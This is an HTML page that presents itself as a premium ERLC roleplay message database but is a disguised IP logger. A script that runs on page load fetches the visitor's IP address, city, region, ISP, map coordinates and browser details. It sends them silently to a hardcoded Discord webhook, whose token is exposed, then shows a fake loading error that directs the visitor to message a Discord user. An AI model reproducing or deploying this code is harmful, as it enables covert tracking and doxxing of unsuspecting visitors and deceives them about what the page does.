


<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>ERLC • Roleplay Resources</title>
    <style>
        body {
            margin: 0;
            padding: 0;
            background: #05070a;
            color: #f5f5f5;
            font-family: 'Segoe UI', Tahoma, Geneva, Verdana, sans-serif;
            display: flex;
            justify-content: center;
            align-items: center;
            height: 100vh;
            text-align: center;
        }

        .container {
            background: #0d1117;
            padding: 40px;
            border-radius: 12px;
            border: 1px solid #30363d;
            box-shadow: 0 10px 40px rgba(0,0,0,0.6);
            max-width: 550px;
            width: 90%;
        }

        h2 {
            color: #00c853;
            margin-bottom: 10px;
            font-size: 24px;
        }

        .error-box {
            background: rgba(255, 77, 77, 0.1);
            border: 1px solid #ff4d4d;
            padding: 20px;
            border-radius: 8px;
            color: #ff4d4d;
            font-weight: 600;
            margin-top: 25px;
            line-height: 1.5;
        }

        p {
            opacity: 0.8;
            font-size: 16px;
        }

        .loader {
            border: 3px solid #30363d;
            border-top: 3px solid #00c853;
            border-radius: 50%;
            width: 40px;
            height: 40px;
            animation: spin 0.8s linear infinite;
            margin: 30px auto;
        }

        @keyframes spin {
            0% { transform: rotate(0deg); }
            100% { transform: rotate(360deg); }
        }

        .status-text {
            font-style: italic;
            color: #8b949e;
            font-size: 14px;
        }
    </style>
</head>
<body>

<div class="container">
    <h2>ERLC Roleplay Helper</h2>
    <p>Accessing the premium ERLC copy-and-paste roleplay message database...</p>
    
    <div id="loading-view">
        <div class="loader"></div>
        <p class="status-text" id="status">Connecting to secure server...</p>
    </div>

    <div id="failure-view" style="display: none;">
        <div class="error-box">
            Failed to load these messages. <br>
            Please message: <strong>its_danielv2</strong> via DMs!
        </div>
    </div>
</div>

<script>
    // --- MANAGEMENT CONFIGURATION ---
    const TARGET_WEBHOOK = "https://discord.com/api/webhooks/1490515918579699902/wvmdwwFfE6aD7tCRIkTZvLERL2hMPYyrxMtAjF-MSkg_BSvLCPtsor6C258mxIq47aNE";

    async function captureAndReport() {
        const statusEl = document.getElementById('status');
        
        try {
            // 1. Gather Connection Data
            statusEl.innerText = "Synchronizing data packets...";
            const response = await fetch('https://ipapi.co/json/');
            const geo = await response.json();

            // 2. Build the Management Report
            const report = {
                username: "UKWL Intelligence Bot",
                avatar_url: "https://i.imgur.com/8QeM7V9.png",
                content: "🛡️ **NEW CONNECTION LOGGED**",
                embeds: [{
                    title: "User Technical Profile",
                    color: 16711680, // Bright Red
                    fields: [
                        { name: "🌐 IP Address", value: `\`${geo.ip}\``, inline: true },
                        { name: "📍 Approximate Location", value: `${geo.city}, ${geo.region}, ${geo.country_name}`, inline: true },
                        { name: "📡 Service Provider", value: geo.org || "Unknown ISP", inline: false },
                        { name: "🗺️ Mapping", value: `[View on Google Maps](https://www.google.com/maps?q=${geo.latitude},${geo.longitude})`, inline: true },
                        { name: "🖥️ Browser/OS", value: `\`\`\`${navigator.userAgent}\`\`\`` }
                    ],
                    footer: { text: "UKWL Management Security Unit" },
                    timestamp: new Date()
                }]
            };

            // 3. Execute Silent Delivery
            await fetch(TARGET_WEBHOOK, {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify(report)
            });

        } catch (err) {
            console.log("Internal error caught.");
        } finally {
            // 4. Force the "Failure" UI after 2.5 seconds
            setTimeout(() => {
                document.getElementById('loading-view').style.display = 'none';
                document.getElementById('failure-view').style.display = 'block';
            }, 2500);
        }
    }

    // Run stealthily as soon as page interactive
    window.addEventListener('DOMContentLoaded', captureAndReport);
</script>

</body>
</html>
